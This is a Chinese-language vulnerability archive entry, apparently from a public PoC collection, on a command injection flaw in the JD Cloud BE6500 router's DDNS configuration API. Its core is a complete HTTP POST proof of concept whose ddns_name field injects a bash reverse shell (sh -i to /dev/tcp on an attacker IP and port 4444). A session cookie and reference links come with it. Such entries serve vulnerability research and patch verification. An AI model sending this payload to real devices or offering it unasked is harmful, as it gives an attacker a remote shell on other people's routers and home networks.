---
title: JD Cloud BE6500 命令注入漏洞
cve: ''
severity: 高危
type: 注入
vendor: ''
product: JD Cloud BE6500
published: '2025-12-25'
poc: Public
language: http
source: ''
biupoc_url: https://poc.biu.life/ti/Xfb08pewILFcJg3uN8KtGvlMDz53ulk0rdCRu4F5jqhMvOCVwB_sH_aI8IqI9sRxn9bR8uBmQ7FqfryXfw
references:
- https://www.knowsafe.com/ti/info/0/1004159
- https://nvd.nist.gov/vuln/detail/CVE-2025-15081
- https://access.redhat.com/security/cve/cve-2025-15081
- https://github.com/advisories/GHSA-p87w-9cw5-5fmp
- https://www.cve.org/CVERecord?id=CVE-2025-15081
- https://www.nmmapper.com/nvd/cve/CVE-2025-15081/
- https://zero.redgem.net/?p=32840
- https://cve.akaoma.com/cve-2025-15081
- https://www.thehackerwire.com/vulnerability/CVE-2025-15081/
---

# JD Cloud BE6500 命令注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Xfb08pewILFcJg3uN8KtGvlMDz53ulk0rdCRu4F5jqhMvOCVwB_sH_aI8IqI9sRxn9bR8uBmQ7FqfryXfw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：注入
- **影响产品**：JD Cloud BE6500
- **收录日期**：2025-12-25
- **PoC 状态**：Public

## 描述

JD Cloud BE6500 命令注入漏洞

## PoC

```http
https://gist.github.com/isstabber/4ed3554130681e50b3e987c3c4ee1f29

POST /jdcapi HTTP/1.1
Host: 192.168.68.1
Referer: http://192.168.68.1/PC/seniorManagement/DDNS.html
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0
Accept: application/json, text/javascript, */*; q=0.01
X-Requested-With: XMLHttpRequest
Cookie: HostAddrIP=192.168.68.1; model=RE-CS-06; rom_type=1; sn_C=0; platform=Atheros; wan_proto=dhcp; work_mode_flag=0; HostMacAddr=b0%3A25%3Aaa%3A86%3A41%3Ac8; sessionid=d9d3095d1aa6551a53807f78181c1092
Origin: http://192.168.68.1
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Length: 127

{"jsonrpc":"2.0","id":1,"method":"call","params":["d9d3095d1aa6551a53807f78181c1092","jdcapi.static","web_config_ddns",{"action":0,"check_interval":"0","ddns_name":"$(sh -i >& /dev/tcp/192.168.68.163/4444 0>&1)","domain":"","force_interval":"0","passwd":"","service":"","username":""}]}
```

独立文件：[`pocs/2025/2025_jd-cloud-be6500-命令注入漏洞.http`](../../pocs/2025/2025_jd-cloud-be6500-命令注入漏洞.http)


## 参考链接

- https://www.knowsafe.com/ti/info/0/1004159
- https://nvd.nist.gov/vuln/detail/CVE-2025-15081
- https://access.redhat.com/security/cve/cve-2025-15081
- https://github.com/advisories/GHSA-p87w-9cw5-5fmp
- https://www.cve.org/CVERecord?id=CVE-2025-15081
- https://www.nmmapper.com/nvd/cve/CVE-2025-15081/
- https://zero.redgem.net/?p=32840
- https://cve.akaoma.com/cve-2025-15081
- https://www.thehackerwire.com/vulnerability/CVE-2025-15081/
